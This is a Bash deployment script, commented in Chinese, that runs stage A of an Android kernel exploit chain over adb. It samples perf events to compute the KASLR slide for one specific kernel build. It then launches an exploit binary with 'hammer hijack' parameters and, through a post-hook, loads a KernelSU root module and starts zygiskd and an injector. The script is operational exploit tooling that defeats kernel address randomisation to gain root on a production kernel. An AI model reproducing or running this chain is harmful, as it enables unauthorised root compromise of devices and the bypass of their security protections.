#!/usr/bin/env bash
# deploy/02-stage-a.sh —— 段 A：采样 → 求 KASLR slide → 打靶 → KSU → zygiskd → injector → kill zygote
#
# 这一段跑完 App 会退出、system_server 会重启几次，属正常。
# 结束时 post.sh 会写 POST-A DONE；injector 随后独立跑（等 60s → 起 lspd → 注入）。
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

EXPECT_KERNEL="${EXPECT_KERNEL:-5.4.281-qgki-g00caa393cdd5}"
FORCE="${FORCE:-0}"
TIMEOUT_POST="${TIMEOUT_POST:-900}"

need_device

# ---------- 0. 前置检查 ----------
hr
say "前置检查"

krel=$(ash uname -r | tr -d '\r')
echo "kernel=$krel"
if [ "$krel" != "$EXPECT_KERNEL" ]; then
  die "内核不匹配（期望 $EXPECT_KERNEL）。ctrl.txt 的符号地址只对这个内核有效，换成别的内核等于瞎猜。"
fi

KSU_N=$(ash 'grep -c "^kernelsu " /proc/modules 2>/dev/null' | tr -d '\r')
if [ "${KSU_N:-0}" -gt 0 ] && [ "$FORCE" != "1" ]; then
  die "本 boot 已经打过靶（KSU 在 /proc/modules 里）。一次开机一枪：请先 adb reboot，或 FORCE=1 强制（不推荐）。"
fi

for n in perfips pr absmod kernelsu_prod.ko fixuts_dev.ko post.sh injector.sh chk3.sh ctrl.txt; do
  sz=$(ash "stat -c %s $DEV_TMP/$n 2>/dev/null" | tr -d '\r')
  [ -n "$sz" ] || die "设备上缺 $DEV_TMP/$n —— 先跑 bash deploy/01-setup.sh"
done

echo "perf_event_paranoid=$(ash cat /proc/sys/kernel/perf_event_paranoid 2>/dev/null | tr -d '\r')"
echo "kptr_restrict=$(ash cat /proc/sys/kernel/kptr_restrict 2>/dev/null | tr -d '\r')"
echo "selinux=$(ash getenforce 2>/dev/null | tr -d '\r')"

mkdir -p "$WORK_DIR"

# ---------- 1. 采样 ----------
hr
say "[1/4] perfips 采样（15s 预热 + 173 轮，约 1–2 分钟）"
ash "rm -f $DEV_TMP/ips.txt; timeout 180 $DEV_TMP/perfips 15 173 > $DEV_TMP/ips.txt 2>/dev/null"
lines=$(ash "wc -l < $DEV_TMP/ips.txt" | tr -d '\r')
say "采样行数=${lines:-0}"
[ "${lines:-0}" -gt 1000 ] || die "采样太少（$DEV_TMP/ips.txt），perf_event_open 可能被拦"

say "拉到本地 $WORK_DIR/ips.txt"
a pull "$DEV_TMP/ips.txt" "$WORK_DIR/ips.txt" >/dev/null || die "pull ips.txt 失败"

# ---------- 2. 求 slide ----------
hr
say "[2/4] 抽样 + 求 KASLR slide"
# 与 App 端一致：每 8 行取 1 行、最多 15000 样本
awk 'NR%8==0' "$WORK_DIR/ips.txt" | head -15000 > "$WORK_DIR/sample.txt"
PY=""
for c in python3 python py; do
  if command -v "$c" >/dev/null 2>&1; then PY="$c"; break; fi
done
[ -n "$PY" ] || die "找不到 python（需要 python3）"

slide_rc=0
slide_out=$("$PY" "$DEPLOY_DIR/slide.py" "$WORK_DIR/sample.txt" --ctrl "$ASSET_DIR/ctrl.txt") || slide_rc=$?
printf '%s\n' "$slide_out" | sed 's/^/  /'
[ "$slide_rc" -eq 0 ] || die "求 slide 失败（NOSLIDE 就是证据不足，不要猜；换一次开机重来）"
SLIDE=$(printf '%s\n' "$slide_out" | awk '/^SLIDE /{print $2}')
[ -n "$SLIDE" ] || die "slide.py 没输出 SLIDE 行"
say "SLIDE = $SLIDE"

# ---------- 3. 打靶 ----------
hr
say "[3/4] 打靶（后台跑，随后轮询 post_prod2.out）"
say "  提示：打靶成功会触发 framework 软重启，adb 可能短暂掉线 30–60s，属正常"
ash "rm -f $DEV_TMP/post_prod2.out $DEV_TMP/inject_result.txt $DEV_TMP/pr.log"

PRCMD="nohup setsid $DEV_TMP/pr $SLIDE hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=$DEV_TMP/post.sh > $DEV_TMP/pr.log 2>&1 < /dev/null &"
ash "$PRCMD"
say "已下发打靶命令"

# ---------- 4. 轮询 ----------
hr
say "[4/4] 等 POST-A DONE（最多 ${TIMEOUT_POST}s）"
waited=0
done_flag=0
while [ "$waited" -lt "$TIMEOUT_POST" ]; do
  sleep 5
  waited=$((waited+5))
  tail_out=$(ash "tail -6 $DEV_TMP/post_prod2.out 2>/dev/null" 2>/dev/null | tr -d '\r')
  if printf '%s' "$tail_out" | grep -q 'POST-A DONE'; then
    done_flag=1
    break
  fi
  if [ $((waited % 30)) -eq 0 ]; then
    say "  t=${waited}s  $(printf '%s' "$tail_out" | tail -1)"
  fi
done

hr
say "post_prod2.out 尾部"
ash "tail -40 $DEV_TMP/post_prod2.out 2>/dev/null" | tr -d '\r' | sed 's/^/  /'
say "pr.log 尾部（打靶自身输出）"
ash "tail -15 $DEV_TMP/pr.log 2>/dev/null" | tr -d '\r' | sed 's/^/  /'

hr
if [ "$done_flag" -eq 1 ]; then
  say "段 A 完成（POST-A DONE）"
  if ash "grep -q 'READY_FOR_B=1' $DEV_TMP/post_prod2.out 2>/dev/null"; then
    say "READY_FOR_B=1 ⇒ 可进段 B（injector 会在 60s 后自己起 lspd 并注入）"
  fi
  say "下一步：bash deploy/03-stage-b.sh（约 2 分钟后跑，它会自己等）"
else
  die "超时没等到 POST-A DONE；看上面 post_prod2.out / pr.log 尾部定位"
fi
